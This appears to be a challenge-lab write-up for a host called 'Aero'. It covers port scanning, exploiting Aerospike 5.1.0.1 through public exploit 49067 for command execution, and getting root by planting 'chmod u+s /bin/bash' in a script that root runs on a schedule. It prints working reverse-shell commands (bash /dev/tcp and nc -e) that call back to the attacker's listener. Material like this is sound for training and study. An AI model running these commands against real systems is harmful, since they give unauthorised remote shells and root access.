## Initial Foothold

Port scan `192.168.150.143`
```
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.3
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.4 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    Apache/2.4.41 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET POST OPTIONS HEAD
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
81/tcp   open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-methods: 
|_  Supported Methods: GET POST OPTIONS HEAD
|_http-title: Test Page for the Nginx HTTP Server on Fedora
|_http-server-header: Apache/2.4.41 (Ubuntu)
443/tcp  open  http    Apache httpd 2.4.41
| http-methods: 
|_  Supported Methods: GET POST OPTIONS HEAD
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
3000/tcp open  ppp?
3001/tcp open  nessus?
3306/tcp open  mysql   MySQL (unauthorized)
Service Info: Host: 192.168.131.143; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```
Ports
- 21 (ftp) - anonymous login not allowed
- 80 (web) - default apache page. From feroxbuster, `/sub` directory shows that it is using Pico cms. Maybe there is a login page or something.
- 81 (web) - nginx on fedora. Feroxbuster nothing.
- 443 (web) - it is like a clone of 80.
- 3306 (mysql) - Try default creds but failed.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Aero]
└─$ mysql -u root -p -h 192.168.150.143 --skip-ssl
Enter password: 
ERROR 1130 (HY000): Host '192.168.45.205' is not allowed to connect to this MySQL server
```

`http://192.168.150.143/0` shows that we are using Pico 3.0.0-alpha.2. Searchsploit has no exploits targeting that version. We try to bust other directories.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Aero]
└─$ gobuster dir -u http://192.168.150.143/content -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt  -k -t 30 
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Aero]
└─$ gobuster dir -u http://192.168.150.143/api -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt  -k -t 30

===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.150.143/api
[+] Method:                  GET
[+] Threads:                 30
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
heartbeat            (Status: 200) [Size: 178]
Progress: 29999 / 29999 (100.00%)
===============================================================
Finished
===============================================================
```

Navigate to `http://192.168.150.143/api/heartbeat`. We get the below entries.
```
0	
serviceName	"mysql"
status	"online"
1	
serviceName	"postgres"
status	"online"
2	
serviceName	"aerospike"
status	"online"
3	
serviceName	"OpenSSH"
status	"online"
```

We don't know the aerospike version but on exploitdb there is Aerospike Database 5.1.0.3 - OS Command Execution. `https://www.exploit-db.com/exploits/49067`. Edit this line in the code as it misconfigured the version.
```
## line 79
	fixed = [5,1,0,3]
```

Another error. This time it is missing the poc.lua file. We went to google and downloaded that file.
```
┌──(myenv)─(kali㉿kali)-[~/offsec/challengelab/OSCPA/Aero]
└─$ python3 49067.py --ahost 192.168.150.143 --cmd 'ls'                                
[+] aerospike build info: 5.1.0.1

[+] looks vulnerable
[+] populating dummy table.
[+] writing to test.cve202013151
[+] wrote UnZDUtmqqIbJZTug
[+] registering udf
[-] whoops, couldn't register the udf /home/kali/offsec/challengelab/OSCPA/Aero/poc.lua
Traceback (most recent call last):
  File "/home/kali/offsec/challengelab/OSCPA/Aero/49067.py", line 175, in <module>
    _exploit(cfg)
    ~~~~~~~~^^^^^
  File "/home/kali/offsec/challengelab/OSCPA/Aero/49067.py", line 124, in _exploit
    _register_udf(client, cfg)
    ~~~~~~~~~~~~~^^^^^^^^^^^^^
  File "/home/kali/offsec/challengelab/OSCPA/Aero/49067.py", line 47, in _register_udf
    raise e
  File "/home/kali/offsec/challengelab/OSCPA/Aero/49067.py", line 44, in _register_udf
    client.udf_put(cfg.udfpath)
    ~~~~~~~~~~~~~~^^^^^^^^^^^^^
exception.LuaFileNotFound: (1302, 'cannot open script file', 'src/main/client/udf.c', 172, False)
```

This time the command works.
```
┌──(myenv)─(kali㉿kali)-[~/offsec/challengelab/OSCPA/Aero]
└─$ python3 49067.py --ahost 192.168.150.143 --cmd 'ls'
[+] aerospike build info: 5.1.0.1

[+] looks vulnerable
[+] populating dummy table.
[+] writing to test.cve202013151
[+] wrote LxgMGJHTNuAuYItF
[+] registering udf
[+] issuing command "ls"
access.log
bin
boot
cdrom
dev
error.log
etc
home
lib
lib32
lib64
libx32
lost+found
media
mnt
opt
proc
root
run
sbin
snap
srv
swap.img
sys
tmp
usr
var
```

Tried 3 reverse shell commands. Only the last one worked.
```
┌──(myenv)─(kali㉿kali)-[~/offsec/challengelab/OSCPA/Aero]
└─$ python3 49067.py --ahost 192.168.150.143 --cmd '/bin/sh -i >& /dev/tcp/192.168.45.205/443 0>&1'
[+] aerospike build info: 5.1.0.1

[+] looks vulnerable
[+] populating dummy table.
[+] writing to test.cve202013151
[+] wrote wyaQFipZNBKwswvf
[+] registering udf
[+] issuing command "/bin/sh -i >& /dev/tcp/192.168.45.205/443 0>&1"

┌──(myenv)─(kali㉿kali)-[~/offsec/challengelab/OSCPA/Aero]
└─$ python3 49067.py --ahost 192.168.150.143 --cmd 'nc 192.168.45.205 443 -e /bin/sh'              
[+] aerospike build info: 5.1.0.1

[+] looks vulnerable
[+] populating dummy table.
[+] writing to test.cve202013151
[+] wrote meroBPcdXTKMerep
[+] registering udf
[+] issuing command "nc 192.168.45.205 443 -e /bin/sh"

┌──(myenv)─(kali㉿kali)-[~/offsec/challengelab/OSCPA/Aero]
└─$ python3 49067.py --ahost 192.168.150.143 --netcatshell --lhost=192.168.45.205 --lport=443
[+] aerospike build info: 5.1.0.1

[+] looks vulnerable
[+] populating dummy table.
[+] writing to test.cve202013151
[+] wrote yQOHQktLxThUOAGj
[+] registering udf
[+] sending payload, make sure you have a listener on 192.168.45.205:443.....
```

Obtained reverse shell.

## Privesc
- `sudo -l` - can't access 
- Check SUID - Nothing
- Check capabilities - Nothing

We uploaded linpeas.sh and pspy64. In pspy64, `/usr/bin/asinfo` and `/bin/asinfo` keeps getting called.
```
python /usr/bin/asinfo -v STATUS 
2026/12/03 10:32:00 CMD: UID=0     PID=84899  | /bin/sh -c asadm --asinfo-mode -e "'STATUS'" 
2026/12/03 10:32:00 CMD: UID=0     PID=84900  | python2.7 /opt/aerospike/bin/asadm --asinfo-mode -e 'STATUS' 
2026/12/03 10:32:00 CMD: UID=0     PID=84901  | python2.7 /opt/aerospike/bin/asadm --asinfo-mode -e 'STATUS' 
2026/12/03 10:32:00 CMD: UID=0     PID=84902  | sh -c uname -p 2> /dev/null 
2026/12/03 10:32:01 CMD: UID=0     PID=84907  | grep -q timed out 
2026/12/03 10:32:01 CMD: UID=0     PID=84906  | python /bin/asinfo -v STATUS

lrwxrwxrwx  1 root   root      25 Dec  7  2019  asinfo -> /opt/aerospike/bin/asinfo 
```

We edit asinfo by adding in `chmod u+s /bin/bash` line.
```
#!/bin/sh
""":"
chmod u+s /bin/bash
for interp in python python2 ; do
   command -v > /dev/null "$interp" && exec "$interp" "$0" "$@" 
done
echo >&2 "No Python interpreter found!"
exit 1
":"""
```

Afterwards, wait 1 minute before running `bash -p` to get a root shell.